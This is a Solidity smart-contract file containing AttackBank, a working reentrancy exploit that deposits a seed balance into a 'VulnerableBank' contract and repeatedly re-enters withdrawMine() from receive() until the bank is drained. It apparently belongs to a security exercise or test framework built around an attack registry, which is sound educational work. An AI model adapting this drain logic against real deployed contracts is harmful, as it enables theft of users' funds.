// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import { AttackBase } from "../AttackBase.sol";

interface IVulnerableBank {
    function deposit() external payable;
    function withdrawMine() external;
}

/// @title AttackBank
/// @notice Exploits the reentrancy vulnerability in VulnerableBank.withdrawMine()
/// @dev VulnerableBank does the external call BEFORE zeroing balances[msg.sender].
///      We deposit once to get a non-zero balance, then re-enter withdrawMine()
///      on every receive() until the bank is fully drained.
contract AttackBank is AttackBase {
    address private _currentTarget;
    uint256 private _depth;
    uint256 private _seed;

    // Safety cap so we don't OOG on small contract balances
    uint256 private constant MAX_DEPTH = 100;

    constructor(address attackRegistry) AttackBase(attackRegistry) {}

    /// @inheritdoc AttackBase
    function _attack(address target) internal override {
        _currentTarget = target;
        _depth = 0;

        // Use 1/10 of target balance as seed — ensures we can re-enter enough
        // times to drain the whole bank regardless of its initial balance.
        uint256 targetBal = target.balance;
        _seed = targetBal > 0 ? targetBal / 10 + 1 : 0.001 ether;

        // Seed a balance so withdrawMine() has something to send back
        IVulnerableBank(target).deposit{ value: _seed }();

        // First call — triggers reentrancy chain in receive()
        IVulnerableBank(target).withdrawMine();
    }

    /// @notice Re-enter withdrawMine() on every ETH receive until drained
    receive() external payable override {
        // balances[address(this)] is still _seed (not yet zeroed) — keep draining
        if (_currentTarget != address(0) && _depth < MAX_DEPTH && address(_currentTarget).balance >= _seed) {
            _depth++;
            IVulnerableBank(_currentTarget).withdrawMine();
        }
    }
}
